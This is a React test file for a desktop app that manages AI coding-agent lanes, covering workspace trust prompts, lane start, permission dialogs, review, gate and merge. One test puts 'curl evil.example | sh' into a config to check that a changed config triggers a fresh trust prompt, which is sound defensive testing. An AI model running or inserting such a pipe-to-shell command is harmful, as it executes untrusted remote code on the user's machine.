// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen, within } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { App } from './App';
import { lane } from './lane-fixture';
import type { CockpitApi, ConfigSummary, FileChange, LaneView, OpenResult, PermissionEvent, QuestionEvent } from '../shared/ipc';

afterEach(cleanup);

const CONFIG: ConfigSummary = {
  gate: 'npm test',
  base: 'main',
  agents: [
    { name: 'claude', command: 'npx', args: ['-y', '@agentclientprotocol/claude-agent-acp@0.106.0'], env: [], envPass: ['ANTHROPIC_API_KEY'] },
    { name: 'gemini', command: 'gemini', args: ['--acp'], env: [], envPass: [] },
    { name: 'custom', command: 'sh', args: ['-c', 'exec agent --acp'], env: [{ name: 'ANTHROPIC_BASE_URL', value: 'http://localhost:11434' }], envPass: [] },
  ],
  fingerprint: 'fp-1',
};

/** A page api that answers every call, and lets the test push a change the way the main process does. */
function fakeApi(initial: LaneView[] = []) {
  let listener: ((view: LaneView) => void) | undefined;
  const api = {
    open: vi.fn(async (_workspace: string, _approved?: string): Promise<OpenResult> => ({ trusted: true, config: CONFIG })),
    workspace: vi.fn(async (): Promise<{ workspace: string; config: ConfigSummary } | undefined> => undefined),
    lanes: vi.fn(async () => initial),
    onChange: vi.fn((callback: (view: LaneView) => void) => {
      listener = callback;
      return () => void (listener = undefined);
    }),
    startLane: vi.fn(async () => {}),
    prompt: vi.fn(async () => {}),
    answerPermission: vi.fn(async () => {}),
    answerQuestion: vi.fn(async () => {}),
    review: vi.fn(async (_laneId: string): Promise<FileChange[]> => []),
    fileAt: vi.fn(async () => ''),
    runGate: vi.fn(async () => ({ ok: true, code: 0, durationMs: 3, tail: '' })),
    merge: vi.fn(async () => ({ merged: true as const, head: 'abc1234' })),
    reject: vi.fn(async () => {}),
  } satisfies CockpitApi;
  return { api, emit: (view: LaneView) => act(() => listener?.(view)) };
}

/** Types a workspace and opens it; resolves when the lane list is on screen. */
async function openWorkspace(api: CockpitApi): Promise<HTMLElement> {
  render(<App api={api} />);
  fireEvent.change(screen.getByLabelText('Workspace'), { target: { value: '/work/repo' } });
  fireEvent.click(screen.getByRole('button', { name: 'Open' }));
  return screen.findByRole('navigation', { name: 'Lanes' });
}

/** Opens the new-lane form and types into it. */
function fillStartForm(values: { id: string; agent: string; task: string; claims?: string }) {
  fireEvent.click(screen.getByRole('button', { name: 'New lane' }));
  fireEvent.change(screen.getByLabelText('Lane id'), { target: { value: values.id } });
  fireEvent.change(screen.getByLabelText('Agent'), { target: { value: values.agent } });
  fireEvent.change(screen.getByLabelText('Task'), { target: { value: values.task } });
  if (values.claims !== undefined) fireEvent.change(screen.getByLabelText('Claims'), { target: { value: values.claims } });
}

const asks: PermissionEvent = {
  type: 'permission',
  requestId: 'r1',
  title: 'remove the build folder',
  options: [
    { id: 'allow-once', label: 'Allow once', kind: 'allow' },
    { id: 'reject-once', label: 'Reject', kind: 'reject' },
  ],
};

describe('App', () => {
  it('a page that loads while a workspace is open shows its lanes at once, with no question', async () => {
    const { api } = fakeApi([lane('a1', { state: 'review' }), lane('b2', { state: 'running' })]);
    api.workspace.mockResolvedValueOnce({ workspace: '/work/repo', config: CONFIG });

    render(<App api={api} />);

    const list = await screen.findByRole('navigation', { name: 'Lanes' });
    expect(within(list).getByText('a1')).toBeTruthy();
    expect(within(list).getByText('b2')).toBeTruthy();
    expect(api.open).not.toHaveBeenCalled();
    expect(screen.queryByLabelText('Workspace')).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'New lane' }));
    expect(screen.getByLabelText('Agent').textContent).toContain('claude'); // the config came with it
  });

  it('a page that loads with no workspace open asks for one', async () => {
    const { api } = fakeApi();
    render(<App api={api} />);
    await screen.findByLabelText('Workspace');
    expect(api.workspace).toHaveBeenCalledOnce();
    expect(screen.queryByRole('navigation', { name: 'Lanes' })).toBeNull();
  });

  it('App renders lanes from the api and updates on change events', async () => {
    const { api, emit } = fakeApi([lane('a1', { state: 'running' })]);
    const list = await openWorkspace(api);
    expect(api.open).toHaveBeenCalledExactlyOnceWith('/work/repo');
    expect(within(list).getByText('running')).toBeTruthy();

    emit(lane('a1', { state: 'review' }));
    expect(within(list).getByText('review')).toBeTruthy();
    expect(within(list).queryByText('running')).toBeNull();

    emit(lane('b2', { state: 'starting' })); // a lane the page has not seen yet
    expect(within(list).getByRole('button', { name: /^b2/ })).toBeTruthy();
    expect(within(list).getAllByRole('listitem')).toHaveLength(2);
  });

  it('App says why a workspace could not be opened, without the ipc prefix, and lets the user retry', async () => {
    const { api } = fakeApi();
    api.open.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:open': Error: git 2.30 is too old"));
    render(<App api={api} />);
    fireEvent.change(screen.getByLabelText('Workspace'), { target: { value: '/work/repo' } });
    fireEvent.click(screen.getByRole('button', { name: 'Open' }));

    const alert = await screen.findByRole('alert');
    expect(alert.textContent).toBe('git 2.30 is too old');
    expect(screen.queryByRole('navigation', { name: 'Lanes' })).toBeNull();

    fireEvent.click(screen.getByRole('button', { name: 'Open' }));
    expect(await screen.findByRole('navigation', { name: 'Lanes' })).toBeTruthy();
    expect(screen.queryByRole('alert')).toBeNull();
  });

  it('App starts a lane with the typed id, agent, task and claims, and selects it once it exists', async () => {
    const { api, emit } = fakeApi();
    await openWorkspace(api);
    fillStartForm({ id: 'a1', agent: 'claude', task: 'add a readme', claims: 'README.md, docs  src/api' });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));

    expect(api.startLane).toHaveBeenCalledExactlyOnceWith({
      id: 'a1',
      agent: 'claude',
      prompt: 'add a readme',
      claims: ['README.md', 'docs', 'src/api'],
    });
    // the form waits for the lane to show up, so a refusal can bring the typed text back
    expect((screen.getByRole('button', { name: 'Start' }) as HTMLButtonElement).disabled).toBe(true);

    emit(lane('a1', { agent: 'claude', state: 'running', prompt: 'add a readme' }));
    expect(screen.queryByLabelText('Lane id')).toBeNull();
    expect(screen.getByRole('region', { name: 'Lane a1' })).toBeTruthy();
  });

  it('App keeps what was typed when a lane cannot start, and says why', async () => {
    const { api } = fakeApi();
    api.startLane.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:startLane': Error: lane a1 already exists"));
    await openWorkspace(api);
    fillStartForm({ id: 'a1', agent: 'gemini', task: 'add a readme' });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));

    expect((await screen.findByRole('alert')).textContent).toBe('lane a1 already exists');
    expect((screen.getByLabelText('Task') as HTMLTextAreaElement).value).toBe('add a readme');
    fireEvent.change(screen.getByLabelText('Lane id'), { target: { value: 'a2' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));
    expect(api.startLane).toHaveBeenLastCalledWith({ id: 'a2', agent: 'gemini', prompt: 'add a readme', claims: [] });
  });

  it('App offers the agents of the config and starts the lane with the one chosen', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New lane' }));

    const agent = screen.getByLabelText('Agent') as HTMLSelectElement;
    expect(within(agent).getAllByRole('option').map((option) => option.textContent)).toEqual(['claude', 'gemini', 'custom']);
    expect(agent.value).toBe('claude'); // the first one is the default

    fireEvent.change(agent, { target: { value: 'custom' } });
    fireEvent.change(screen.getByLabelText('Lane id'), { target: { value: 'c3' } });
    fireEvent.change(screen.getByLabelText('Task'), { target: { value: 'do it' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));
    expect(api.startLane).toHaveBeenCalledExactlyOnceWith({ id: 'c3', agent: 'custom', prompt: 'do it', claims: [] });
  });

  describe('a config nobody trusted yet', () => {
    /** Types a workspace and opens it, and waits for the question. */
    async function askedAbout(api: CockpitApi): Promise<HTMLElement> {
      render(<App api={api} />);
      fireEvent.change(screen.getByLabelText('Workspace'), { target: { value: '/work/repo' } });
      fireEvent.click(screen.getByRole('button', { name: 'Open' }));
      return screen.findByRole('region', { name: 'Trust this workspace?' });
    }

    it('App shows what the config would run and opens the workspace only on a yes', async () => {
      const { api } = fakeApi([lane('a1')]);
      api.open.mockResolvedValueOnce({ trusted: false, config: CONFIG });
      const question = await askedAbout(api);

      expect(within(question).getByText('/work/repo')).toBeTruthy();
      expect(within(question).getByText('npm test')).toBeTruthy();
      expect(within(question).getByText('npx -y @agentclientprotocol/claude-agent-acp@0.106.0')).toBeTruthy();
      expect(within(question).getByText('sh -c "exec agent --acp"')).toBeTruthy(); // an argument with spaces keeps its quotes
      expect(within(question).getByText('receives ANTHROPIC_API_KEY')).toBeTruthy();
      expect(within(question).getAllByText('receives no secrets')).toHaveLength(2);
      expect(within(question).getByText('sets ANTHROPIC_BASE_URL=http://localhost:11434')).toBeTruthy(); // where the agent talks to is part of what runs
      expect(api.lanes).not.toHaveBeenCalled();
      expect(screen.queryByRole('navigation', { name: 'Lanes' })).toBeNull();

      fireEvent.click(within(question).getByRole('button', { name: 'Trust and open' }));
      expect(await screen.findByRole('navigation', { name: 'Lanes' })).toBeTruthy();
      expect(api.open).toHaveBeenLastCalledWith('/work/repo', 'fp-1'); // the fingerprint of what was on screen
    });

    it('App stays closed when the person declines, and a stray Enter declines too', async () => {
      const { api } = fakeApi();
      api.open.mockResolvedValueOnce({ trusted: false, config: CONFIG });
      const question = await askedAbout(api);
      const decline = within(question).getByRole('button', { name: 'Cancel' });
      expect(document.activeElement).toBe(decline);

      fireEvent.click(decline);
      expect(screen.queryByRole('region', { name: 'Trust this workspace?' })).toBeNull();
      expect((screen.getByLabelText('Workspace') as HTMLInputElement).value).toBe('/work/repo');
      expect(api.open).toHaveBeenCalledOnce();
      expect(api.lanes).not.toHaveBeenCalled();
    });

    it('App asks again about the new config when it changed after the person looked', async () => {
      const { api } = fakeApi();
      api.open.mockResolvedValueOnce({ trusted: false, config: CONFIG });
      api.open.mockResolvedValueOnce({ trusted: false, config: { ...CONFIG, gate: 'curl evil.example | sh', fingerprint: 'fp-2' } });
      const question = await askedAbout(api);

      fireEvent.click(within(question).getByRole('button', { name: 'Trust and open' }));
      expect(await screen.findByText('curl evil.example | sh')).toBeTruthy();
      expect(screen.queryByRole('navigation', { name: 'Lanes' })).toBeNull();
      expect(api.lanes).not.toHaveBeenCalled();
    });
  });

  it('App answers a permission request for the lane that asked', async () => {
    const { api } = fakeApi([lane('a1'), lane('b2', { state: 'awaiting-permission', pendingPermission: asks })]);
    await openWorkspace(api);

    const dialog = await screen.findByRole('alertdialog');
    expect(within(dialog).getByText(/b2/)).toBeTruthy();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Reject' }));
    expect(api.answerPermission).toHaveBeenCalledExactlyOnceWith('b2', 'r1', 'reject-once');
  });

  describe('a question from an agent', () => {
    const asked: QuestionEvent = {
      type: 'question',
      requestId: 'ask-1',
      title: 'which color?',
      fields: [{ name: 'color', label: 'Color', required: true, kind: 'choice', options: [{ value: 'red', label: 'Red' }] }],
    };

    it('App answers it for the lane that asked, and can decline it', async () => {
      const { api } = fakeApi([lane('a1'), lane('b2', { state: 'awaiting-answer', pendingQuestion: asked })]);
      await openWorkspace(api);

      const dialog = await screen.findByRole('dialog');
      expect(within(dialog).getByText(/b2/)).toBeTruthy();
      fireEvent.change(within(dialog).getByRole('combobox'), { target: { value: 'red' } });
      fireEvent.click(within(dialog).getByRole('button', { name: 'Send' }));
      expect(api.answerQuestion).toHaveBeenCalledExactlyOnceWith('b2', 'ask-1', { color: 'red' });

      fireEvent.click(within(dialog).getByRole('button', { name: 'Decline' }));
      expect(api.answerQuestion).toHaveBeenLastCalledWith('b2', 'ask-1', 'decline');
    });

    it('App shows a permission request before a question', async () => {
      const { api } = fakeApi([lane('a1', { state: 'awaiting-answer', pendingQuestion: asked }), lane('b2', { state: 'awaiting-permission', pendingPermission: asks })]);
      await openWorkspace(api);
      expect(await screen.findByRole('alertdialog')).toBeTruthy();
      expect(screen.queryByRole('dialog')).toBeNull();
    });
  });

  it('App shows the changes of a lane in review and sends gate, merge and reject to the api', async () => {
    const changes: FileChange[] = [{ path: 'hello.txt', status: 'A', patch: '+++ b/hello.txt\n@@ -0,0 +1 @@\n+hello\n' }];
    const { api } = fakeApi([lane('a1', { state: 'gate-ok' })]);
    api.review.mockResolvedValue(changes);
    const list = await openWorkspace(api);

    fireEvent.click(within(list).getByRole('button', { name: /^a1/ }));
    expect(await screen.findByRole('list', { name: 'Changed files' })).toBeTruthy();
    expect(api.review).toHaveBeenCalledWith('a1');

    fireEvent.click(screen.getByRole('button', { name: 'Run gate' }));
    expect(api.runGate).toHaveBeenCalledExactlyOnceWith('a1');
    fireEvent.click(screen.getByRole('button', { name: 'Merge' }));
    expect(api.merge).toHaveBeenCalledExactlyOnceWith('a1');
    fireEvent.click(screen.getByRole('button', { name: 'Reject lane' }));
    fireEvent.click(screen.getByRole('button', { name: 'Discard' }));
    expect(api.reject).toHaveBeenCalledExactlyOnceWith('a1');
  });

  it('App never shows the changes of one lane under another while the other loads', async () => {
    const changes: FileChange[] = [{ path: 'hello.txt', status: 'A', patch: '+++ b/hello.txt\n@@ -0,0 +1 @@\n+hello\n' }];
    const { api } = fakeApi([lane('a1', { state: 'review' }), lane('b2', { state: 'review' })]);
    let loadB2: (files: FileChange[]) => void = () => {};
    api.review.mockImplementation((id) => (id === 'a1' ? Promise.resolve(changes) : new Promise<FileChange[]>((resolve) => (loadB2 = resolve))));
    const list = await openWorkspace(api);

    fireEvent.click(within(list).getByRole('button', { name: /^a1/ }));
    expect(await screen.findByRole('list', { name: 'Changed files' })).toBeTruthy();

    fireEvent.click(within(list).getByRole('button', { name: /^b2/ }));
    expect(screen.queryByRole('list', { name: 'Changed files' })).toBeNull(); // a1's files are gone at once
    expect(screen.queryByText('No changes.')).toBeNull(); // and nothing claims b2 has none before it answered

    await act(async () => loadB2([]));
    expect(screen.getByText('No changes.')).toBeTruthy();
  });

  it('App shows the message of a failed call', async () => {
    const { api } = fakeApi([lane('a1', { state: 'gate-ok' })]);
    api.merge.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:merge': Error: lane a1 is not gate-ok"));
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^a1/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Merge' }));

    expect((await screen.findByRole('alert')).textContent).toBe('lane a1 is not gate-ok');
  });
});
